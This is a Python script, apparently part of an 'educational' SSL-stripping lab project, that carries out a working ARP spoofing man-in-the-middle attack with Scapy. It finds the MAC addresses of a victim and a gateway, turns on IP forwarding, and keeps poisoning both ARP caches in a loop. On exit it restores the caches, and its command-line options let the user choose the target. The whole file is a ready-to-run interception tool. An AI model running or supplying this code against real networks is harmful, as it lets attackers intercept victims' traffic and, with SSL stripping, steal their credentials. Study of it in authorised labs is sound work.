#!/usr/bin/env python3
"""
ARP Spoofing implementation for SSL Stripping attack.
Educational implementation using Scapy for packet crafting.
"""

import os
import sys
import time
import signal
import argparse
from scapy.all import ARP, Ether, sendp, getmacbyip, conf

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from src.utils.config import (
    SERVER_IP, CLIENT_IP, ATTACKER_IP,
    ARP_POISON_INTERVAL
)
from src.utils.logger import get_logger

# Global flag for graceful shutdown
running = True
logger = None


def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully"""
    global running
    print("\n[*] Stopping ARP spoofing...")
    running = False


def get_mac_address(ip, interface=None):
    """
    Get MAC address for given IP address

    Args:
        ip: IP address to lookup
        interface: Network interface to use (optional)

    Returns:
        MAC address as string, or None if not found
    """
    try:
        if interface:
            conf.iface = interface

        mac = getmacbyip(ip)
        if mac:
            return mac

        # Alternative method using ARP request
        from scapy.all import srp
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_request_broadcast = broadcast / arp_request
        answered_list = srp(arp_request_broadcast, timeout=2, verbose=False)[0]

        if answered_list:
            return answered_list[0][1].hwsrc

        return None

    except Exception as e:
        print(f"[-] Error getting MAC for {ip}: {e}")
        return None


def enable_ip_forwarding():
    """Enable IP forwarding to maintain network connectivity"""
    try:
        # Enable IP forwarding
        os.system('echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null')
        print("[+] IP forwarding enabled")
        return True
    except Exception as e:
        print(f"[-] Failed to enable IP forwarding: {e}")
        return False


def disable_ip_forwarding():
    """Disable IP forwarding on cleanup"""
    try:
        os.system('echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null')
        print("[+] IP forwarding disabled")
    except Exception as e:
        print(f"[-] Failed to disable IP forwarding: {e}")


def send_arp_poison(target_ip, target_mac, spoof_ip, interface=None):
    """
    Send ARP poison packet

    Args:
        target_ip: IP address of target host
        target_mac: MAC address of target host
        spoof_ip: IP address to spoof (gateway/victim)
        interface: Network interface to use

    Returns:
        True if successful, False otherwise
    """
    try:
        # Create ARP reply packet
        # op=2 means ARP reply (vs op=1 for request)
        # psrc is the IP we're claiming to be
        # pdst is who we're sending it to
        # hwdst is their MAC address
        arp_packet = ARP(
            op=2,                    # ARP reply
            psrc=spoof_ip,           # Spoofed IP (pretend to be this IP)
            pdst=target_ip,          # Target's IP
            hwdst=target_mac         # Target's MAC
        )

        # Send packet
        if interface:
            sendp(Ether(dst=target_mac) / arp_packet, iface=interface, verbose=False)
        else:
            sendp(Ether(dst=target_mac) / arp_packet, verbose=False)

        return True

    except Exception as e:
        print(f"[-] Error sending ARP packet: {e}")
        return False


def restore_arp_table(target_ip, target_mac, real_ip, real_mac, interface=None, count=5):
    """
    Restore ARP table to original state

    Args:
        target_ip: Target's IP address
        target_mac: Target's MAC address
        real_ip: Real IP address (to restore)
        real_mac: Real MAC address (to restore)
        interface: Network interface
        count: Number of packets to send
    """
    print(f"[*] Restoring ARP table for {target_ip}")

    try:
        # Send correct ARP information
        arp_packet = ARP(
            op=2,
            psrc=real_ip,
            hwsrc=real_mac,
            pdst=target_ip,
            hwdst=target_mac
        )

        for _ in range(count):
            if interface:
                sendp(Ether(dst=target_mac) / arp_packet, iface=interface, verbose=False)
            else:
                sendp(Ether(dst=target_mac) / arp_packet, verbose=False)
            time.sleep(0.2)

        print(f"[+] ARP table restored for {target_ip}")

    except Exception as e:
        print(f"[-] Error restoring ARP table: {e}")


def display_arp_cache(host_ip):
    """Display current ARP cache (for verification)"""
    try:
        result = os.popen(f'ip neigh show').read()
        print(f"\n[*] ARP cache (for verification):")
        print(result)
    except Exception as e:
        print(f"[-] Could not display ARP cache: {e}")


def arp_spoof_attack(target_ip, gateway_ip, interface=None, verbose=True):
    """
    Main ARP spoofing attack function

    Args:
        target_ip: Victim's IP address
        gateway_ip: Gateway/router IP address
        interface: Network interface to use
        verbose: Enable verbose logging
    """
    global running, logger

    logger = get_logger()

    print("\n" + "="*70)
    print("ARP SPOOFING ATTACK")
    print("="*70)
    print(f"Target (Victim):  {target_ip}")
    print(f"Gateway (Spoof):  {gateway_ip}")
    print(f"Interface:        {interface or 'default'}")
    print(f"Interval:         {ARP_POISON_INTERVAL} seconds")
    print("="*70 + "\n")

    # Get MAC addresses
    print("[*] Discovering MAC addresses...")
    target_mac = get_mac_address(target_ip, interface)
    gateway_mac = get_mac_address(gateway_ip, interface)

    if not target_mac:
        print(f"[-] Could not find MAC address for target: {target_ip}")
        return False

    if not gateway_mac:
        print(f"[-] Could not find MAC address for gateway: {gateway_ip}")
        return False

    print(f"[+] Target MAC:  {target_mac}")
    print(f"[+] Gateway MAC: {gateway_mac}")

    logger.info("MAC addresses discovered",
                target_ip=target_ip, target_mac=target_mac,
                gateway_ip=gateway_ip, gateway_mac=gateway_mac)

    # Enable IP forwarding
    if not enable_ip_forwarding():
        print("[-] Failed to enable IP forwarding. Attack may disrupt network.")

    logger.attack("Starting ARP spoofing", target=target_ip, gateway=gateway_ip)

    # Register signal handler for graceful shutdown
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    print("\n[*] Starting ARP spoofing...")
    print("[*] Press Ctrl+C to stop\n")

    packet_count = 0

    try:
        while running:
            # Poison target's ARP cache (tell target we are the gateway)
            send_arp_poison(target_ip, target_mac, gateway_ip, interface)

            # Poison gateway's ARP cache (tell gateway we are the target)
            send_arp_poison(gateway_ip, gateway_mac, target_ip, interface)

            packet_count += 2

            if verbose:
                print(f"\r[+] Packets sent: {packet_count}", end='', flush=True)

            if packet_count % 10 == 0:
                logger.attack("ARP packets sent", count=packet_count)

            time.sleep(ARP_POISON_INTERVAL)

    except KeyboardInterrupt:
        print("\n[*] Interrupted by user")

    finally:
        print("\n\n[*] Cleaning up...")

        # Restore ARP tables
        restore_arp_table(target_ip, target_mac, gateway_ip, gateway_mac, interface)
        restore_arp_table(gateway_ip, gateway_mac, target_ip, target_mac, interface)

        # Disable IP forwarding
        disable_ip_forwarding()

        logger.info("ARP spoofing stopped", total_packets=packet_count)
        logger.success("Cleanup completed")

        print(f"\n[+] Total packets sent: {packet_count}")
        print("[+] ARP spoofing stopped\n")

    return True


def main():
    """Main function"""
    parser = argparse.ArgumentParser(
        description='ARP Spoofing for SSL Stripping Attack (Educational Purpose)',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic usage with defaults from config
  sudo python3 arp_spoof.py

  # Specify custom target and gateway
  sudo python3 arp_spoof.py --target 192.168.1.100 --gateway 192.168.1.1

  # Specify network interface
  sudo python3 arp_spoof.py --interface eth0

  # Less verbose output
  sudo python3 arp_spoof.py --quiet

Note: This tool requires root/sudo privileges to send raw packets.
      Use only in authorized testing environments.
        """
    )

    parser.add_argument(
        '--target', '-t',
        default=CLIENT_IP,
        help=f'Target (victim) IP address (default: {CLIENT_IP})'
    )

    parser.add_argument(
        '--gateway', '-g',
        default=SERVER_IP,
        help=f'Gateway IP address to spoof (default: {SERVER_IP})'
    )

    parser.add_argument(
        '--interface', '-i',
        default=None,
        help='Network interface to use (default: auto-detect)'
    )

    parser.add_argument(
        '--quiet', '-q',
        action='store_true',
        help='Reduce output verbosity'
    )

    args = parser.parse_args()

    # Check for root privileges
    if os.geteuid() != 0:
        print("[-] This script requires root privileges!")
        print("[-] Please run with sudo: sudo python3 arp_spoof.py")
        sys.exit(1)

    # Run the attack
    success = arp_spoof_attack(
        target_ip=args.target,
        gateway_ip=args.gateway,
        interface=args.interface,
        verbose=not args.quiet
    )

    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()
